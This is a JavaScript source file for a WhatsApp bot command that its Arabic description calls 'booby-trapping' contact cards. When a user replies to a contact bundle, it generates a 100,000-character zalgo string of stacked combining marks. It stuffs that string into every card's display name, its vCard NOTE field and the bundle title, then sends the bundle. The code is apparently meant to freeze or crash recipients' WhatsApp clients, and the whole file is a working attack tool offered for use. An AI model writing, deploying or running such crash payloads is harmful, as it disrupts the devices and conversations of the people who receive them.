/**
 * @file src/commands/testo.js
 * @description أمر .تستو لتلغيم مجموعة بطاقات جهات اتصال في رسالة واحدة وإرسالها كمجموعة واحدة في رسالة واحدة بـ 100,000 حرف لكل بطاقة
 */

const FOOTER = `*❃⋅━̊━̊━̊---━̊━̊━̊━̊❄️━̊━̊━̊━̊━̊━̊━̊⋅❃*\n\`❄️ 𝑨𝒍𝒗𝒂𝒓𝒊𝒂\``;
const ZALGO_LENGTH = 100000;

const ZALGO_MARKS = [
    '\u0300', '\u0301', '\u0302', '\u0303', '\u0304', '\u0305', '\u0306', '\u0307',
    '\u0308', '\u0309', '\u030a', '\u030b', '\u030c', '\u030d', '\u030e', '\u030f',
    '\u0310', '\u0311', '\u0312', '\u0313', '\u0314', '\u0315', '\u0316', '\u0317',
    '\u0318', '\u0319', '\u031a', '\u031b', '\u031c', '\u031d', '\u031e', '\u031f',
    '\u0320', '\u0321', '\u0322', '\u0323', '\u0324', '\u0325', '\u0326', '\u0327',
    '\u0328', '\u0329', '\u032a', '\u032b', '\u032c', '\u032d', '\u032e', '\u032f',
    '\u0330', '\u0331', '\u0332', '\u0333', '\u0334', '\u0335', '\u0336', '\u0337',
    '\u0338', '\u0339', '\u033a', '\u033b', '\u033c', '\u033d', '\u033e', '\u033f'
];

function generateZalgo(baseChar = '❄', length = ZALGO_LENGTH) {
    const total = Math.max(0, Number(length) || 0);
    const marksLen = ZALGO_MARKS.length;
    const chunkSize = 5000;
    const chunks = [];
    let remaining = total;

    while (remaining > 0) {
        const currentLen = Math.min(chunkSize, remaining);
        let part = '';
        for (let i = 0; i < currentLen; i++) {
            part += i % 8 === 0 ? baseChar : ZALGO_MARKS[(i + remaining) % marksLen];
        }
        chunks.push(part);
        remaining -= currentLen;
    }

    return chunks.join('');
}

function extractQuotedContactBundle(message) {
    const msg = message?.message || {};
    const contextInfo =
        msg.extendedTextMessage?.contextInfo ||
        msg.imageMessage?.contextInfo ||
        msg.videoMessage?.contextInfo ||
        msg.documentMessage?.contextInfo ||
        msg.contactMessage?.contextInfo ||
        msg.contactsArrayMessage?.contextInfo ||
        null;

    const quoted = contextInfo?.quotedMessage;
    if (!quoted) return { contacts: [], bundleName: '' };

    if (Array.isArray(quoted.contactsArrayMessage?.contacts) && quoted.contactsArrayMessage.contacts.length > 0) {
        return {
            contacts: quoted.contactsArrayMessage.contacts,
            bundleName: quoted.contactsArrayMessage.displayName || ''
        };
    }

    if (quoted.contactMessage) {
        return {
            contacts: [quoted.contactMessage],
            bundleName: quoted.contactMessage.displayName || ''
        };
    }

    return { contacts: [], bundleName: '' };
}

function buildLoadedVcard(rawVcard, fallbackName, zalgoPayload) {
    const cleanPayload = String(zalgoPayload || '').replace(/[\r\n]+/g, '');
    if (rawVcard && typeof rawVcard === 'string') {
        const trimmed = rawVcard.replace(/END:VCARD\s*$/i, '').trim();
        return `${trimmed}\r\nNOTE:${cleanPayload}\r\nEND:VCARD`;
    }

    return [
        'BEGIN:VCARD',
        'VERSION:3.0',
        `FN:${fallbackName}`,
        `N:${fallbackName};;;;`,
        'TEL;TYPE=CELL:+0000000000',
        `NOTE:${cleanPayload}`,
        'END:VCARD'
    ].join('\r\n');
}

export async function testoCommand(ctx) {
    const { sock, message, jid, reply } = ctx;
    const chatId = jid || message?.key?.remoteJid;
    if (!chatId || !sock?.sendMessage) return;

    const sendMsg = async (text) => {
        if (typeof reply === 'function') {
            await reply(text);
        } else {
            await sock.sendMessage(chatId, { text }, message?.key ? { quoted: message } : {});
        }
    };

    try {
        if (message?.key) {
            await sock.sendMessage(chatId, { react: { text: '💥', key: message.key } }).catch(() => {});
        }

        const { contacts, bundleName } = extractQuotedContactBundle(message);
        if (!contacts.length) {
            await sendMsg(`⚠️ قم بالرد على رسالة تحتوي على مجموعة بطاقات جهات اتصال ثم اكتب *تستو*.\n\n${FOOTER}`);
            return;
        }

        const zalgoPayload = generateZalgo('❄', ZALGO_LENGTH);

        const bundledContacts = contacts.map((item, index) => {
            const cleanName = String(item?.displayName || `Contact_${index + 1}`).replace(/[\r\n]+/g, ' ');
            const loadedName = `${cleanName} ${zalgoPayload}`;
            const vcard = buildLoadedVcard(item?.vcard, cleanName, zalgoPayload);

            return {
                displayName: loadedName,
                vcard
            };
        });

        const baseBundleTitle = String(bundleName || `Contacts (${bundledContacts.length})`).replace(/[\r\n]+/g, ' ');
        const groupDisplayName = `${baseBundleTitle} ${zalgoPayload}`;
        const quoteOpts = message?.key ? { quoted: message } : {};

        await sock.sendMessage(
            chatId,
            {
                contacts: {
                    displayName: groupDisplayName,
                    contacts: bundledContacts
                }
            },
            quoteOpts
        );
    } catch (err) {
        const reason = err?.message || 'حدث خطأ أثناء توليد أو إرسال مجموعة البطاقات';
        await sendMsg(`❌ تعذّر تنفيذ أمر تستو (${reason}).\n\n${FOOTER}`);
    }
}

export default {
    name: 'تستو',
    command: ['تستو'],
    category: 'tools',
    description: 'تلغيم مجموعة بطاقات جهات اتصال في رسالة واحدة وإرسالها كمجموعة واحدة بـ 100,000 حرف لكل بطاقة',
    handler: testoCommand
};
